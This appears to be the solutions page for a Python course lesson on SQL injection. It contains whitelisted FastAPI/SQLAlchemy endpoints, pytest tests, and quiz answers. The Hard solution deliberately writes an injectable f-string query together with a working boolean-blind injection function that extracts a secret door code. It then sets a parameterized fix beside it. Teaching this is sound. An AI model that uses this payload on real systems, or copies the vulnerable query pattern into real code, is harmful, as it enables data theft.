# Lesson 63: Solutions

## Easy

1. Open.
2. Closed. The value travels separately.
3. Closed.
4. Open! `text()` makes the word of the visitor a part of the command.
5. Closed against new commands, because it is a list. But a word such as `-R` could still be read as an option. `["ls", "--", word]` prevents that.

## Medium

`my_sort.py`:

```python
from typing import Literal

from fastapi import FastAPI
from sqlalchemy import select
from sqlalchemy.orm import Session

from lessons.lesson_63_injection.library import Book, filled

app = FastAPI()
engine = filled()

SORTS = {
    "title": Book.title.asc(),
    "-title": Book.title.desc(),
    "pages": Book.pages.asc(),
    "-pages": Book.pages.desc(),
}


@app.get("/books")
def list_books(
    sort: Literal["title", "-title", "pages", "-pages"] = "title",
) -> list[str]:
    with Session(engine) as session:
        return list(session.scalars(select(Book.title).order_by(SORTS[sort])))
```

`test_my_sort.py`:

```python
import pytest
from fastapi.testclient import TestClient

from lessons.lesson_63_injection.my_sort import app

client = TestClient(app)


@pytest.mark.parametrize(
    ("sort", "first"),
    [
        ("title", "Dune"),
        ("-title", "Persuasion"),
        ("pages", "Persuasion"),
        ("-pages", "Emma"),
    ],
)
def test_all_four_directions(sort: str, first: str) -> None:
    assert client.get("/books", params={"sort": sort}).json()[0] == first


@pytest.mark.parametrize("sort", ["id", "--pages", "CASE WHEN 1 THEN pages END"])
def test_everything_else_is_refused(sort: str) -> None:
    assert client.get("/books", params={"sort": sort}).status_code == 422
```

## Hard

`my_thief.py`:

```python
from fastapi import FastAPI
from fastapi.testclient import TestClient
from sqlalchemy import text
from sqlalchemy.orm import Session

from lessons.lesson_63_injection.library import filled

app = FastAPI()
engine = filled()


@app.get("/count")
def count(word: str) -> int:
    question = f"SELECT count(*) FROM books WHERE title LIKE '%{word}%'"
    with Session(engine) as session:
        return session.scalar(text(question))


def steal(client: TestClient) -> str:
    code = ""
    for place in range(1, 5):
        for digit in "0123456789":
            guess = f"(SELECT substr(door_code,{place},1)='{digit}' FROM librarians)"
            word = f"zzz%' OR {guess} --"
            if client.get("/count", params={"word": word}).json() > 0:
                code += digit
                break
    return code
```

No title contains `zzz`. So the number is 0, unless the question after `OR` is true. Then **all** books count.

`my_count.py`:

```python
from fastapi import FastAPI
from sqlalchemy import func, select
from sqlalchemy.orm import Session

from lessons.lesson_63_injection.library import Book, filled

app = FastAPI()
engine = filled()


@app.get("/count")
def count(word: str) -> int:
    question = (
        select(func.count())
        .select_from(Book)
        .where(Book.title.icontains(word, autoescape=True))
    )
    with Session(engine) as session:
        return session.scalar(question)
```

`test_my_thief.py`:

```python
from fastapi.testclient import TestClient

from lessons.lesson_63_injection import my_count, my_thief


def test_a_number_is_enough_for_a_thief() -> None:
    assert my_thief.steal(TestClient(my_thief.app)) == "4711"


def test_the_safe_version_betrays_nothing() -> None:
    client = TestClient(my_count.app)
    assert my_thief.steal(client) == ""
    assert client.get("/count", params={"word": "une"}).json() == 1
```

## Quiz

1. Command and data come in one text.
2. A gap in the command. The value travels beside it, and is never read as a command.
3. It is a part of the command itself. The database must know it before it can plan its work.
4. The answer does not show the secret, but something in the answer depends on it: the order, a number, or the time.
5. It hurts honest people such as Mr. O'Brien, and attackers find other ways, for example where no quote is needed, as in `ORDER BY`.
